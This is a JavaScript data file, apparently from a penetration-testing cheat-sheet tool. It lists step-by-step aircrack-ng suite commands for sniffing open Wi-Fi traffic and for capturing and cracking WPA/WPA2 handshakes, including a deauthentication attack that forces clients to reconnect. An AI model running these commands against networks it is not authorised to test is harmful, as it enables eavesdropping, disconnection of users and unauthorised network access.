usefullCommandList["wireless_techniques"] = [
    {
        chapter: "OPN",
        chapter_commands: [
            {
                title: "Capture traffic on a specific 2.4 GHz channel",
                explanation: "",
                language: synt_bash,
                command: "Capture all (Wi-Fi) radio signals: channel 6 (2.4 Ghz)",
                command_variation: `# 1. kill interfering processes
sudo airmon-ng check kill

# 2. monitor mode (creates e.g. {{NIC}}mon)
sudo airmon-ng start {{NIC}}

# 3. scan for the target - note SSID (OPN=open), BSSID, confirm CH 6
sudo airodump-ng --band bg {{NIC}}mon

# 4. tune to channel 6 (2.4 GHz is 20 MHz, no width needed)
sudo iw dev {{NIC}}mon set channel 6

# 5. turn on wireshark on the {{NIC}}mon NIC - see the traffic
...`
            },
        ]
    },
    {
        chapter: "WPA2",
        chapter_commands: [
            {
                title: "WPA/WPA2 handshake capture & cracking (air toolset)",
                explanation: "Use 'air toolset' to capture and crack WiFi handshakes",
                language: synt_bash,
                command: "WPA/WPA2 handshake capture & cracking",
                command_variation: `# 1. kill processes that could interfere with the wireless card
airmon-ng check kill

# 2. put your wireless interface into monitor mode (often wlan0)
airmon-ng start {{NIC}}

# 3. capture packets and write them to a file - note the 'BSSID' and 'CHANNEL' of the target access point
airodump-ng --band abg -w capture_file {{NIC}}mon

# 4A. monitor a specific BSSID with a specific channel
sudo airodump-ng wlan0mon --bssid '{{BSSID}}' -w CAPTURED -c {{CHANNEL}}

# 4B. while running airodump-ng (4A), open a new terminal and deauthenticate a connected client to force a reauthentication
# add -c 'STATIONMAC' as additional option to deauth a specific client
sudo aireplay-ng -0 5 -a '{{BSSID}}' {{NIC}}mon

# 5. once a handshake is captured - you will see something like underneath in the top right corner: 
# 'WPA handshake: EE:55:B8:09:D4:A0' OR 'PMKID FOUND: EE:55:B8:09:D4:A0'

# 6. Try cracking the handshake with aircrack-ng and a wordlist (handshake is saved in the .cap file)
aircrack-ng -w /usr/share/wordlists/rockyou.txt CAPTURED-01.cap`
            },

        ]
    },
];

